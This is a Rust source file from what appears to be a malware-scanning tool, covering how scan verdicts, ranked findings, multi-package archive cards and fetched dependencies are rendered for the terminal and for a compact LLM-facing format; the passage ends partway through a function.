//! The terminal result card, the `--format tiny` writer, and the
//! human-facing account of fetched dependencies.

use std::borrow::Cow;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::fmt::Write as _;
use std::io;
use std::path::Path;

use cleave::output::terminal_width;
use cleave::{Criticality, FileAnalysis, Finding};
use fletch::fetch::FetchRecord;

use super::render_context::{Fetched, ReportIndex, fetched_subjects, registry_only};
use super::verdict::{graver, trait_family, worst_first};
use super::{
    ARCHIVE_DELIMITER, EmbeddedFile, MemberEvals, Reason, ScanResult, archive_leaf, is_inside,
};
use crate::fetch::DependencyRegistry;
use crate::hopper::ReviewLabel;
use crate::interpret::Interpretation;
use crate::model::{Classification, Decision, Level};
use crate::output::{self, BloomMark, DependencyStatus, Ink, TerminalTrait};

/// Write the `--format tiny` view (machine/LLM-facing, never colored): one
/// ML-verdict line — the gate, the model probability, matched false-positive
/// level — then the annotated code context.
pub(crate) fn write_tiny(out: &mut dyn io::Write, r: &ScanResult) -> io::Result<()> {
    let class = r.classification;
    // The bloom flag rides the machine line as `bloom=known-bad|conflicted` — the
    // machine-readable analog of the terminal 🚩/🏴 (the JSON envelope is untouched).
    let bloom = r
        .bloom_mark
        .map_or_else(String::new, |m| format!(" bloom={}", m.tiny_str()));
    let fp_level = match (r.level, class) {
        // Benign is not always "fired nowhere": everything above the suspicious
        // ceiling (L3000) grades benign while still carrying the rung it fired
        // on, up to the grid max (L25000). Report that rung — dropping it hid
        // the whole loose tail from the LLM-facing render. A benign file that
        // fired at no level has nothing to report and keeps the bare line.
        (Level::At(lvl), _) => format!(" fp-level=L{lvl}"),
        (_, Classification::Benign) => String::new(),
        (Level::Clean, _) => " fp-level=L-1".to_string(),
        (Level::Manual, _) => " fp-level=-".to_string(),
    };
    writeln!(
        out,
        "scan {class} confidence={:.3}{fp_level}{bloom}",
        r.probability
    )?;
    if let Some(llm) = &r.interpretation {
        out.write_all(format_llm_line(llm, Ink::plain()).as_bytes())?;
    }
    out.write_all(r.rendered_context.as_bytes())
}

/// One-line LLM verdict, colored by the blended outcome. Shown under the ML
/// verdict in terminal output when `--llm` produced a result; `ink` is
/// [`Ink::plain`] for `--format tiny` (LLM-facing output is never colored).
fn format_llm_line(llm: &Interpretation, ink: Ink) -> String {
    let p = output::palette();
    let graded = match llm {
        Interpretation::Failed(failed) => {
            return format!(
                "llm {}  {}\n",
                ink.fg(p.suspicious, "error"),
                ink.fg(p.dim, &failed.error),
            );
        }
        Interpretation::Graded(graded) => graded,
    };
    let outcome = ink.fg_bold(
        output::class_color(graded.outcome),
        &graded.outcome.to_string(),
    );
    format!(
        "llm {} \u{2192} {outcome} blended={:.3}  {}\n",
        ink.fg(p.dim, graded.grade.as_str()),
        graded.blended,
        ink.fg(p.dim, &graded.interpretation),
    )
}

/// `text` from a sample on one card line: runs of whitespace (newlines and
/// tabs included) become one space, and every other character a terminal
/// would act on is shown escaped ([`output::tty_text`]), never dropped, so an
/// escape sequence or a bidi override in a name stays visible as evidence.
fn terminal_safe_text(text: &str) -> String {
    let collapsed = text.split_whitespace().collect::<Vec<_>>().join(" ");
    output::tty_text(&collapsed).into_owned()
}

fn terminal_identity_tokens(text: &str) -> Vec<String> {
    let mut normalized = String::with_capacity(text.len());
    for ch in text.chars() {
        if ch.is_alphanumeric() {
            normalized.extend(ch.to_lowercase());
        } else {
            normalized.push(' ');
        }
    }
    normalized.split_whitespace().map(str::to_owned).collect()
}

fn terminal_label_contains_identity(label: &str, identity: &str) -> bool {
    let label = Path::new(label)
        .file_name()
        .and_then(std::ffi::OsStr::to_str)
        .unwrap_or(label);
    let label = terminal_identity_tokens(label);
    let identity = terminal_identity_tokens(identity);
    !identity.is_empty()
        && label
            .windows(identity.len())
            .any(|candidate| candidate == identity.as_slice())
}

/// The provenance row a card can carry above its digest: what the registry
/// said about the artifact, from `--registry-map`. Empty for a scan of a file
/// nobody collected.
#[derive(Debug, Default)]
pub(super) struct CardProvenance {
    pub(super) registry: Option<String>,
}

/// What a terminal card says about the artifact besides its findings.
pub(super) struct CardHead<'a> {
    pub(super) decision: &'a Decision,
    /// The artifact's own reading, before any member or dependency raised it.
    pub(super) own: Classification,
    /// What raised `decision` above `own`, for the banner; see [`raised_by`].
    pub(super) raised_by: Option<String>,
    /// What a review ruled these bytes to be, when Uplink said one did: the
    /// stamp carries its mark in place of a confidence.
    pub(super) review: Option<ReviewLabel>,
    pub(super) reasons: &'a [Reason],
    pub(super) interpretation: Option<&'a Interpretation>,
    /// Uplink's reason, when no LLM interpretation was asked for.
    pub(super) uplink_reason: Option<&'a str>,
    pub(super) sha256: &'a str,
    pub(super) label: &'a str,
    pub(super) bloom_mark: Option<BloomMark>,
    pub(super) provenance: CardProvenance,
}

impl CardHead<'_> {
    /// Whether a review cleared the artifact and the rules left it there.
    pub(super) fn cleared(&self) -> bool {
        self.review == Some(ReviewLabel::Good) && self.decision.class == Classification::Benign
    }
}

/// What the card claims this artifact *is*, in the row under its name: an
/// identity cleave read out of the bytes themselves.
fn terminal_identity_summary(root: &FileAnalysis, label: &str) -> Option<String> {
    let identity = root.identity.as_ref()?;
    let (what, title) = if let Some(claim) = &identity.title {
        (claim.value.clone(), true)
    } else if let Some(claim) = &identity.name {
        let mut name = claim.value.clone();
        if let Some(version) = &identity.version {
            name.push(' ');
            name.push_str(&version.value);
        }
        (name, false)
    } else if let Some(claim) = &identity.identifier {
        (claim.value.clone(), false)
    } else {
        return None;
    };
    let what = terminal_safe_text(&what);
    if what.is_empty() {
        return None;
    }

    let detail = identity
        .organization
        .as_ref()
        .map(|c| c.value.as_str())
        .or_else(|| identity.producer.as_ref().map(|c| c.value.as_str()))
        .map(terminal_safe_text)
        .filter(|d| !d.is_empty() && !d.eq_ignore_ascii_case(&what));

    // A package name/version already spelled by its filename contributes
    // nothing. Compare semantic tokens so archive punctuation and suffixes do
    // not defeat the check (`nordpass 1.0.2` == `nordpass-1.0.2.tgz`). A
    // document title or identity carrying producer information still earns the
    // line because it adds a useful claim about the artifact.
    if !title && detail.is_none() && terminal_label_contains_identity(label, &what) {
        return None;
    }

    let what = if title { format!("“{what}”") } else { what };
    Some(match detail {
        Some(d) => format!("{what} · {d}"),
        None => what,
    })
}

fn terminal_finding_path(path: &str) -> String {
    if let Some(decoded) = decoded_region_display_path(path) {
        return decoded;
    }
    let path = collapse_decoded_dup(path);
    let leaf = archive_leaf(&path);
    let name = leaf.rsplit('/').next().unwrap_or(leaf);
    terminal_safe_text(name)
}

fn terminal_note_line(file: &FileAnalysis, finding_id: &str) -> Option<u64> {
    let notes = cleave::context::notes(&file.findings, &file.context);
    let note = notes
        .iter()
        .flatten()
        .find(|n| n.id.as_str() == finding_id)?;
    context_line_at(file, note.off)
}

/// The source line holding byte `offset` of `file`, when one of its context
/// windows covers that byte and knows its line. Byte offsets are precise but
/// add little triage value in the compact trait grid; without a line, the
/// file name is the useful anchor.
fn context_line_at(file: &FileAnalysis, offset: u64) -> Option<u64> {
    let window = file.context.iter().find(|w| {
        offset
            .checked_sub(w.loc)
            .is_some_and(|rel| usize::try_from(rel).is_ok_and(|rel| rel < w.data.len()))
    })?;
    let base = window.line?;
    let upto = usize::try_from(offset - window.loc).unwrap_or(usize::MAX);
    let added = window.data[..upto].iter().filter(|&&b| b == b'\n').count();
    Some(base.saturating_add(u64::try_from(added).unwrap_or(u64::MAX)))
}

/// Where a finding sits, for its card row: a line in the primary file, or a
/// member path with its line when it is known.
fn terminal_finding_location(
    by_id: &HashMap<u32, &FileAnalysis>,
    primary_id: Option<u32>,
    file: &FileAnalysis,
    finding: &Finding,
) -> String {
    // A composite reads from the member its sources point at; anything else
    // from its own file's notes.
    let (file, line) = file
        .composite_sources
        .get(finding.id.as_str())
        .and_then(|sources| {
            sources
                .iter()
                .find(|s| s.line.is_some() || s.offset.is_some())
                .or_else(|| sources.first())
        })
        .and_then(|source| Some((*by_id.get(&source.file)?, source.line)))
        .unwrap_or_else(|| (file, terminal_note_line(file, finding.id.as_str())));
    if Some(file.id) == primary_id {
        return line.map_or_else(String::new, |line| format!("line {line}"));
    }
    let mut location = terminal_finding_path(&file.path);
    if let Some(line) = line {
        let _ = write!(location, ":{line}");
    }
    location
}

/// Whether a finding points at a place in the bytes — a matched span, or a
/// composite leg at a line or offset — rather than describing the file as a
/// whole: a member count, an entropy figure, a name. A notable whole-file
/// property is a fact about the artifact, not evidence of what it does, so
/// the card leaves it to the JSON; the same rule keeps the LLM view to
/// annotations beside code.
fn finding_is_anchored(file: &FileAnalysis, finding: &Finding) -> bool {
    file.composite_sources
        .get(finding.id.as_str())
        .is_some_and(|sources| {
            sources
                .iter()
                .any(|s| s.line.is_some() || s.offset.is_some())
        })
        || !cleave::types::finding_spans(finding).is_empty()
}

/// Whether a finding belongs to the file that lists it.
///
/// `src` alone is not the test. It marks an *inherited copy* — the finding was
/// located in a member below and that member will report it — but a cross-file
/// composite carries source provenance too (`composite_sources` records the
/// members it drew from) while being native to no member at all: it exists only
/// on the container. Filtering on `src.is_none()` alone would drop every
/// container-scope conclusion from the card while the JSON keeps it. cleave's
/// `select_ids` and `compact.rs` draw the same distinction.
fn finding_is_native(file: &FileAnalysis, finding: &Finding) -> bool {
    finding.src.is_none() || file.composite_sources.contains_key(finding.id.as_str())
}

/// The (at most three) findings a card shows for `files`, the first of which is
/// the card's primary file: strongest severity first, shallower layers before
/// deeper ones, one per behavioral family before a second from any. Nothing
/// weaker than `floor` is listed (see [`row_floor`]), and a notable finding
/// must be anchored ([`finding_is_anchored`]). One hostile finding ends the
/// list: it is sufficient for triage, and further rows only repeat support for
/// a verdict the first already makes unambiguously.
fn terminal_top_traits(files: &[&FileAnalysis], floor: Criticality) -> Vec<TerminalTrait> {
    top_traits(files, floor, 1)
}

/// [`terminal_top_traits`], ending at `hostile_rows` hostile findings rather
/// than one: a card whose verdict rests on several rules agreeing shows that
/// many.
fn top_traits(
    files: &[&FileAnalysis],
    floor: Criticality,
    hostile_rows: usize,
) -> Vec<TerminalTrait> {
    let by_id: HashMap<u32, &FileAnalysis> = files.iter().map(|f| (f.id, *f)).collect();
    let primary_id = files.first().map(|f| f.id);
    let mut deepest: HashMap<&str, u32> = HashMap::new();
    for file in files {
        for finding in file.findings.iter().filter(|f| finding_is_native(file, f)) {
            deepest
                .entry(finding.id.as_str())
                .and_modify(|depth| *depth = (*depth).max(file.depth))
                .or_insert(file.depth);
        }
    }

    let mut ranked: Vec<(&FileAnalysis, &Finding)> = files
        .iter()
        .flat_map(|&file| {
            let deepest = &deepest;
            file.findings.iter().filter_map(move |finding| {
                (finding_is_native(file, finding)
                    && finding.crit >= floor
                    && deepest
                        .get(finding.id.as_str())
                        .is_none_or(|depth| *depth == file.depth)
                    && (finding.crit > Criticality::Notable || finding_is_anchored(file, finding)))
                .then_some((file, finding))
            })
        })
        .collect();
    // Prefer conclusions made at the artifact's shallower layers: a CHM-level
    // dropper conclusion summarizes its embedded HTML primitive, for example.
    // Confidence resolves peers at the same layer. Within one severity, take one
    // conclusion from each behavioral family before spending another row on a
    // close sibling. A weaker tier never displaces an available stronger one.
    ranked.sort_by(|(file_a, a), (file_b, b)| {
        b.crit
            .rank()
            .cmp(&a.crit.rank())
            .then_with(|| file_a.depth.cmp(&file_b.depth))
            .then_with(|| b.conf.total_cmp(&a.conf))
    });

    let mut selected = Vec::with_capacity(3);
    let mut seen_ids = HashSet::new();
    let mut seen_families = HashSet::new();
    for criticality in [
        Criticality::Hostile,
        Criticality::Suspicious,
        Criticality::Notable,
    ] {
        for diversify in [true, false] {
            for &(file, finding) in &ranked {
                if finding.crit != criticality {
                    continue;
                }
                let full_id = finding.id.as_str();
                let base_id = crate::features::trait_path(full_id);
                if seen_ids.contains(base_id) {
                    continue;
                }
                let family = trait_family(full_id);
                if diversify && seen_families.contains(family) {
                    continue;
                }
                let description = if finding.desc.is_empty() {
                    base_id
                        .rsplit('/')
                        .next()
                        .unwrap_or(base_id)
                        .replace('-', " ")
                } else {
                    terminal_safe_text(finding.desc.as_str())
                };
                if description.is_empty() {
                    continue;
                }
                seen_ids.insert(base_id);
                seen_families.insert(family);
                selected.push(TerminalTrait {
                    criticality: finding.crit,
                    description,
                    location: terminal_finding_location(&by_id, primary_id, file, finding),
                });
                let hostile_enough =
                    criticality == Criticality::Hostile && selected.len() >= hostile_rows;
                if hostile_enough || selected.len() == 3 {
                    return selected;
                }
            }
        }
    }
    selected
}

/// The card's head, top-down: verdict rule (or a plain badge when output is
/// not colored) → artifact → claimed identity → registry → SHA-256.
fn card_head(files: &[&FileAnalysis], head: &CardHead<'_>, is_container: bool) -> String {
    let root = files.first().copied();
    let file_type = root.map_or("", |f| f.file_type.as_str());
    let size = root.map_or(0, |f| f.size);
    let decision = head.decision;
    // Each card *leads* with its blank separator (setting it off from the
    // banner or the previous card) and ends flush — the footer brings its own
    // spacing — so a clean scan's quiet summary still hugs the banner.
    let mut out = output::card_top(&output::CardTop {
        class: decision.class,
        probability: decision.probability,
        threshold: decision.threshold,
        level: decision.level,
        review: head.review,
        note: head.raised_by.as_deref(),
        label: head.label,
        file_type,
        size,
        container: is_container,
    });
    let rows = [
        root.and_then(|root| terminal_identity_summary(root, head.label))
            .as_deref()
            .and_then(output::terminal_identity_line),
        head.provenance
            .registry
            .as_deref()
            .and_then(output::terminal_registry_line),
        output::terminal_hash_line(head.sha256, head.bloom_mark),
    ];
    for row in rows.into_iter().flatten() {
        out.push_str(&row);
        out.push('\n');
    }
    out
}

/// The terminal result card for the artifact whose own files are `files`
/// (the first is its root): the head, the model's or the LLM's one-line
/// reason, and the three strongest traits across the whole artifact. Plain
/// (piped) output keeps the same information as unframed grep-able lines.
pub(super) fn render_terminal_context(
    files: &[&FileAnalysis],
    head: &CardHead<'_>,
    members: &MemberEvals,
) -> String {
    let is_container = files.iter().any(|f| f.depth > 0);

    // A grab-bag archive (several independent packages zipped together) reads
    // far better as a stack of per-package verdict cards than as one inherited
    // verdict over a flat member list. When the archive holds two or more
    // packages that independently scored suspicious+, switch to that layout.
    // Not for an archive a review cleared: the ruling covers its members, so
    // their own verdict cards would argue with the banner above them.
    if is_container
        && !head.cleared()
        && let Some(cards) = render_archive_cards(files, head, members)
    {
        return cards;
    }

    let mut out = card_head(files, head, is_container);
    if let Some(interp) = output::terminal_interpretation(head.interpretation)
        .or_else(|| head.uplink_reason.map(output::terminal_uplink_reason))
        // Without an LLM, keep the model's compact explanation in the same slot.
        .or_else(|| output::terminal_trailer(head.reasons))
    {
        out.push_str(&interp);
        out.push('\n');
    }

    // A cleared file held at suspicious is held there by the hostile rules
    // that contest the review, so the card lists as many as it takes.
    let contested = head.review == Some(ReviewLabel::Good) && !head.cleared();
    let hostile_rows = if contested {
        crate::remote::CONTESTING_HOSTILE_RULES
    } else {
        1
    };
    let floor = row_floor(head.decision.class, head.review);
    let traits = top_traits(files, floor, hostile_rows);
    let body = output::terminal_trait_rows(&traits, terminal_width());
    if !body.trim().is_empty() {
        out.push_str(&body);
    }
    // Flush ending: the next card (or the footer) supplies the separator.
    while out.ends_with("\n\n") {
        out.pop();
    }
    out
}

/// The weakest finding a card for `verdict` lists. A suspicious or hostile
/// verdict may fill its rows with notable findings, hints at what the model
/// weighed; on a benign card they are unremarkable by definition, so only the
/// static findings that disagree with the verdict show. A file a `review`
/// cleared lists the same few even when the rules still contest it: what
/// contests a person's ruling is a severe finding, never a hint.
fn row_floor(verdict: Classification, review: Option<ReviewLabel>) -> Criticality {
    if verdict >= Classification::Suspicious && review != Some(ReviewLabel::Good) {
        Criticality::Notable
    } else {
        Criticality::Suspicious
    }
}

/// What raised a card's verdict above the artifact's own reading, for its
/// banner: `via <member>` when one of the artifact's own files did, `via N
/// files` when several did, and the dependency (or `N dependencies`) when only
/// fetched content reached the verdict. `None` when the artifact's own reading
/// is the verdict, or when the LLM raised it — its line says why.
pub(super) fn raised_by(
    head: &CardHead<'_>,
    members: &MemberEvals,
    fetched: Fetched<'_>,
    index: &ReportIndex<'_>,
) -> Option<String> {
    let verdict = head.decision.class;
    if head.own >= verdict {
        return None;
    }
    let sidecars: HashSet<u64> = fetched
        .registries
        .iter()
        .map(|r| u64::from(r.file_id))
        .collect();
    let mut external = false;
    let mut own = Vec::new();
    for (&id, member) in members.iter().filter(|(_, m)| m.classification >= verdict) {
        let fetched = u32::try_from(id).is_ok_and(|id| index.is_fetched(id));
        if fetched || sidecars.contains(&id) {
            external = true;
        } else {
            own.push(member);
        }
    }
    match own.as_slice() {
        [member] => return Some(format!("via {}", member_display_path(&member.path))),
        [] => {}
        many => return Some(format!("via {} files", many.len())),
    }
    if !external {
        return None;
    }
    let deps: Vec<String> = fetched_subjects(fetched, index)
        .iter()
        .filter(|s| s.verdict().is_some_and(|v| v.class >= verdict))
        .map(|s| display_locator(&s.edge.locator))
        .chain(
            fetched
                .registries
                .iter()
                .filter(|r| {
                    members
                        .get(&u64::from(r.file_id))
                        .is_some_and(|m| m.classification >= verdict)
                })
                .map(|r| display_locator(&r.locator)),
        )
        .collect();
    Some(match deps.as_slice() {
        [one] => format!("via {one}"),
        [] => "via dependencies".to_string(),
        many => format!("via {} dependencies", many.len()),
    })
}

/// The id of the depth-1 ancestor of `file` — the top-level package it belongs
/// to inside the root archive — or `None` for the root itself. `parent_id` is
/// unreliable here (it is dropped for non-container members during compaction),
/// so membership is decided by path: a file belongs to the depth-1 package whose
/// path is the longest archive-prefix of its own.
fn top_package_id(file: &FileAnalysis, roots: &[(u32, &str)]) -> Option<u32> {
    if file.depth == 0 {
        return None;
    }
    if file.depth == 1 {
        return Some(file.id);
    }
    roots
        .iter()
        .filter(|(_, root)| is_inside(&file.path, root))
        .max_by_key(|(_, root)| root.len())
        .map(|(id, _)| *id)
}

/// One package inside a multi-package archive: its depth-1 root, the worst
/// independent verdict among its files, and those files.
struct Package {
    id: u32,
    decision: Decision,
    members: Vec<u32>,
}

/// The archive layout when every notable member is a single ordinary file:
/// their strongest findings in one aligned grid under `out`'s banner, then a
/// line for what was left out. `total` counts every package, notable or not.
fn member_grid(
    mut out: String,
    notable: &[&Package],
    total: usize,
    by_id: &HashMap<u32, &FileAnalysis>,
) -> Option<String> {
    let mut traits = Vec::new();
    for pkg in notable.iter().take(3) {
        let file = *by_id.get(&pkg.id)?;
        if let Some(mut finding) = terminal_top_traits(&[file], row_floor(pkg.decision.class, None))
            .into_iter()
            .next()
        {
            let path = terminal_safe_text(&package_display_path(&file.path));
            finding.location = finding
                .location
                .strip_prefix("line ")
                .map_or_else(|| path.clone(), |line| format!("{path}:{line}"));
            traits.push(finding);
        }
    }
    out.push_str(&output::terminal_trait_rows(&traits, terminal_width()));
    out.push('\n');
    let additional = notable.len().saturating_sub(traits.len());
    let clean = total.saturating_sub(notable.len());
    let mut omitted = Vec::new();
    if additional > 0 {
        let noun = if additional == 1 { "file" } else { "files" };
        omitted.push(format!("{additional} additional affected {noun}"));
    }
    if clean > 0 {
        let noun = if clean == 1 { "file" } else { "files" };
        omitted.push(format!("{clean} clean {noun} omitted"));
    }
    if !omitted.is_empty() {
        let _ = write!(out, "\n {}\n", omitted.join(" · "));
    }
    Some(out)
}

/// Render a multi-package archive as a stack of independent verdict cards.
///
/// A "grab-bag" archive — several unrelated packages zipped together — is badly
/// served by one inherited verdict over a flat member list: it collapses N
/// distinct malicious packages into a single `HOSTILE` line and buries which
/// file is which. Instead each top-level package inside the archive that scored
/// suspicious+ on its own is framed as its own card (verdict stamp, package
/// name, its findings), clearly nested under the archive banner. The archive's
/// own card is added only when it carries a hostile finding of its own (see
/// [`archive_own_rows`]).
///
/// `None` (fall back to the single-card render) when the archive holds fewer
/// than two independently-notable packages — an ordinary single-package scan is
/// better as the one classic card.
fn render_archive_cards(
    files: &[&FileAnalysis],
    head: &CardHead<'_>,
    members: &MemberEvals,
) -> Option<String> {
    let by_id: HashMap<u32, &FileAnalysis> = files.iter().map(|f| (f.id, *f)).collect();
    let packages = ranked_packages(files, members);
    let notable: Vec<&Package> = packages
        .iter()
        .filter(|p| p.decision.class >= Classification::Suspicious)
        .collect();

    // Fall back to the single classic card unless this is genuinely a grab-bag
    // (two or more independently-notable packages).
    if notable.len() < 2 {
        return None;
    }

    // ── Banner: verdict rule → 📦 name · TYPE · size → hash ──
    let mut out = card_head(files, head, true);
    if let Some(interp) = output::terminal_interpretation(head.interpretation)
        .or_else(|| head.uplink_reason.map(output::terminal_uplink_reason))
    {
        out.push_str(&interp);
        out.push('\n');
    }

    // Ordinary archive members are files, not independent packages. Keep their
    // strongest findings in one aligned grid; reserve cards for nested
    // containers. The archive-level verdict may be inherited from these same
    // members, so it must not force the package-card layout.
    if notable.iter().all(|pkg| {
        pkg.members.len() == 1
            && by_id
                .get(&pkg.id)
                .is_some_and(|file| decoded_region_display_path(&file.path).is_none())
    }) {
        return member_grid(out, &notable, packages.len(), &by_id);
    }

    // Decoded regions are children of the named artifact, not sibling packages.
    // Give them a compact branch tree; real archive members retain the stronger
    // package cards used for grab-bag archives.
    let embedded_tree = notable.iter().all(|pkg| {
        by_id
            .get(&pkg.id)
            .is_some_and(|file| decoded_region_display_path(&file.path).is_some())
    });

    // The root's own conclusion belongs directly beneath the root metadata in a
    // decoded tree. A second card repeating the root filename would imply a
    // sibling object where none exists.
    if let Some(root) = files.first().copied()
        && let Some(rows) = archive_own_rows(files, root)
    {
        if embedded_tree {
            out.push_str(&rows);
            out.push('\n');
        } else {
            out.push('\n');
            out.push_str(&output::terminal_card(
                head.decision.class,
                head.label,
                &root.file_type,
                root.size,
                &rows,
            ));
        }
    }

    // One independently notable child per card or branch, worst first.
    for (index, pkg) in notable.iter().enumerate() {
        let file = by_id.get(&pkg.id);
        let name = file.map_or_else(String::new, |f| package_display_path(&f.path));
        let ptype = file.map_or("", |f| f.file_type.as_str());
        let psize = file.map_or(0, |f| f.size);
        // Rank over every member in the package, then spend exactly three rows
        // on its strongest distinct traits. A large package reads like one
        // artifact instead of a transcript of its member traversal. `members`
        // is in report order, so the package's root still leads.
        let package: Vec<&FileAnalysis> = pkg
            .members
            .iter()
            .filter_map(|id| by_id.get(id).copied())
            .collect();
        let rows = output::terminal_trait_rows(
            &terminal_top_traits(&package, row_floor(pkg.decision.class, None)),
            terminal_width().saturating_sub(2),
        );
        if embedded_tree {
            let last = index + 1 == notable.len();
            out.push_str(&output::terminal_embedded_branch(
                pkg.decision.class,
                &name,
                ptype,
                psize,
                &rows,
                last,
            ));
        } else {
            out.push('\n');
            out.push_str(&output::terminal_card(
                pkg.decision.class,
                &name,
                ptype,
                psize,
                &rows,
            ));
        }
    }

    // Note quiet packages omitted from the detailed cards.
    let omitted = packages.len().saturating_sub(notable.len());
    if omitted > 0 {
        let plural = if omitted == 1 { "package" } else { "packages" };
        let note = format!("{omitted} clean {plural} not shown");
        let _ = writeln!(out, "\n {}", output::fg(output::palette().dim, &note));
    }

    while out.ends_with("\n\n") {
        out.pop();
    }
    Some(out)
}

/// Every top-level package inside the archive (each depth-1 member and the
/// files beneath it), worst first. A package's verdict is the worst
/// independent verdict among its files — exactly how a first-hand scan of that
/// package alone would resolve. A package with no evaluated file is left out.
fn ranked_packages(files: &[&FileAnalysis], members: &MemberEvals) -> Vec<Package> {
    let roots: Vec<(u32, &str)> = files
        .iter()
        .filter(|f| f.depth == 1)
        .map(|f| (f.id, f.path.as_str()))
        .collect();
    let mut members_of: BTreeMap<u32, Vec<u32>> = BTreeMap::new();
    for file in files {
        if let Some(pkg) = top_package_id(file, &roots) {
            members_of.entry(pkg).or_default().push(file.id);
        }
    }
    let mut packages: Vec<Package> = members_of
        .into_iter()
        .filter_map(|(pkg, package_members)| {
            let decision = package_members
                .iter()
                .filter_map(|id| members.get(&u64::from(*id)).map(EmbeddedFile::decision))
                .reduce(graver)?;
            Some(Package {
                id: pkg,
                decision,
                members: package_members,
            })
        })
        .collect();
    // Worst first, so the reader meets the most dangerous package immediately.
    packages.sort_by(|a, b| worst_first(&a.decision, &b.decision).then(a.id.cmp(&b.id)));
    packages
}

/// The trait rows for what the archive `root` says on its own, or `None` when
/// it carries no hostile finding of its own.
///
/// A root finding is the archive's own when it is non-inherited (native to the
/// container — no `src` child pointing into a member) *and* native to nothing
/// below it: a trait that also fired natively on some member (a package's own
/// atomic trait re-evaluated at container scope, or a composite native to one
/// package's container node) is that member's story, already told by its
/// card. What survives is genuinely the archive's own — an atomic match on the
/// container's own bytes, or a composite that spans packages and so is native
/// to no single one. This mirrors cleave's own "native deeper down belongs to
/// the member" rule.
fn archive_own_rows(files: &[&FileAnalysis], root: &FileAnalysis) -> Option<String> {
    let member_native: HashSet<&str> = files
        .iter()
        .filter(|f| f.depth > 0)
        .flat_map(|f| {
            f.findings
                .iter()
                .filter(|x| x.src.is_none())
                .map(|x| x.id.as_str())
        })
        .collect();
    let is_archive_own = |f: &Finding| f.src.is_none() && !member_native.contains(f.id.as_str());
    if !root
        .findings
        .iter()
        .any(|f| f.crit >= Criticality::Hostile && is_archive_own(f))
    {
        return None;
    }
    // The archive's own findings, and the member files their cross-package
    // trails point at — the members must stay in the view so those `↳` legs
    // resolve to real paths, but only the root's findings block is kept.
    let own: HashSet<&str> = root
        .findings
        .iter()
        .filter(|f| is_archive_own(f))
        .map(|f| f.id.as_str())
        .collect();
    let referenced: HashSet<u32> = own
        .iter()
        .filter_map(|id| root.composite_sources.get(*id))
        .flatten()
        .map(|s| s.file)
        .collect();
    let mut own_root = root.clone();
    own_root.findings.retain(|f| own.contains(f.id.as_str()));
    let view: Vec<&FileAnalysis> = files
        .iter()
        .filter(|f| f.id == root.id || referenced.contains(&f.id))
        .map(|&f| if f.id == root.id { &own_root } else { f })
        .collect();
    let rows = output::terminal_trait_rows(
        &terminal_top_traits(&view, Criticality::Notable),
        terminal_width().saturating_sub(2),
    );
    (!rows.trim().is_empty()).then_some(rows)
}

/// Collapse cleave's decoded-region path duplication for display. A region
/// decoded out of a member (a unicode-escape/base64 blob) is pathed as
/// `…!!MEMBER!!MEMBER##encoding@off` — the member repeats around the archive
/// delimiter — which renders as an alarming doubled path. When the segment
/// before `##` is immediately preceded by an identical `!!MEMBER`, drop the
/// duplicate so it reads as `MEMBER##encoding@off`. A no-op for any other path.
fn collapse_decoded_dup(path: &str) -> Cow<'_, str> {
    let Some(enc) = path.rfind("##") else {
        return Cow::Borrowed(path);
    };
    let (head, tail) = path.split_at(enc);
    // The last archive segment before the encoding marker, and everything before
    // it. If that preceding text ends with an identical `!!<segment>`, the member
    // is doubled — keep one copy.
    let Some((rest, seg)) = head.rsplit_once(ARCHIVE_DELIMITER) else {
        return Cow::Borrowed(path);
    };
    if !seg.is_empty()
        && (rest == seg
            || rest
                .strip_suffix(seg)
                .is_some_and(|before| before.ends_with(ARCHIVE_DELIMITER)))
    {
        return Cow::Owned(format!("{rest}{tail}"));
    }
    Cow::Borrowed(path)
}

/// Turn cleave's decoded-region suffix into a compact relationship label.
/// The parent artifact already owns its filename in the summary, so a direct
/// child reads `embedded base64 @ 11096`; a decoded archive member retains only
/// the useful member leaf: `install.js · embedded unicode escape @ 20`.
fn decoded_region_display_path(path: &str) -> Option<String> {
    let path = collapse_decoded_dup(path);
    let (parent, region) = path.rsplit_once("##")?;
    let (encoding, offset) = region.rsplit_once('@')?;
    if encoding.is_empty() || offset.is_empty() {
        return None;
    }
    let encoding = terminal_safe_text(&encoding.replace('-', " "));
    let offset = terminal_safe_text(offset);
    if encoding.is_empty() || offset.is_empty() {
        return None;
    }
    let decoded = format!("embedded {encoding} @ {offset}");
    if parent.contains(ARCHIVE_DELIMITER) {
        let member = terminal_finding_path(parent);
        if !member.is_empty() {
            return Some(format!("{member} \u{00b7} {decoded}"));
        }
    }
    Some(decoded)
}

/// The path of a package relative to the root archive: everything after the
/// first archive delimiter, deeper nesting shown as `/`. `demo.zip!!a.tgz` →
/// `a.tgz`; a bare root path is returned as-is.
fn package_display_path(path: &str) -> String {
    if let Some(decoded) = decoded_region_display_path(path) {
        return decoded;
    }
    path.split_once(ARCHIVE_DELIMITER).map_or_else(
        || path.to_string(),
        |(_, m)| m.replace(ARCHIVE_DELIMITER, "/"),
    )
}

/// One dependency's branch in a card's tree.
struct DependencyBranch {
    status: DependencyStatus,
    locator: String,
    location: String,
    body: String,
}

/// The human-facing account of what a scan fetched: a branch for each
/// dependency worth a look — graded suspicious or hostile, or carrying a
/// suspicious finding however it graded — and for each package whose registry
/// record flags it (pulled, or held for security) though no bytes landed,
/// worst first under one `Dependencies` heading. Each branch is a single line
/// — verdict, locator, where it was declared — over the few rows that explain
/// it, provenance before findings. `None` when no dependency qualifies.
///
/// Nothing is footnoted for the dependencies that stayed quiet. Their count
/// says nothing at the decision point — the streamed fetch summary already
/// reports how many were retrieved — and a section that ends by naming what it
/// declined to show reads as withheld evidence rather than a clean pass.
pub(super) fn render_terminal_fetch_context(
    fetched: Fetched<'_>,
    report: &cleave::AnalysisReport,
    index: &ReportIndex<'_>,
    cleared: bool,
) -> Option<String> {
    let width = terminal_width().min(output::MAX_ROW_WIDTH);
    let rows_width = width.saturating_sub(output::BRANCH_STEM_WIDTH);
    let mut branches = Vec::new();

    for subject in fetched_subjects(fetched, index) {
        // A severe static finding remains an issue even when the model grades
        // these bytes benign. Merely notable dependencies stay out of this view,
        // and under a card a review `cleared` so does a verdict nothing severe
        // backs: the ruling answered for what the artifact declares.
        let verdict = subject.verdict();
        if !subject.has_finding(index, Criticality::Suspicious)
            && (cleared || !verdict.is_some_and(|v| v.class >= Classification::Suspicious))
        {
            continue;
        }
        let rec = subject.edge;
        let view: Vec<&FileAnalysis> = report
            .files
            .iter()
            .filter(|file| {
                subject.files.contains(&file.id)
                    || subject.registry.is_some_and(|r| r.file_id == file.id)
            })
            .collect();
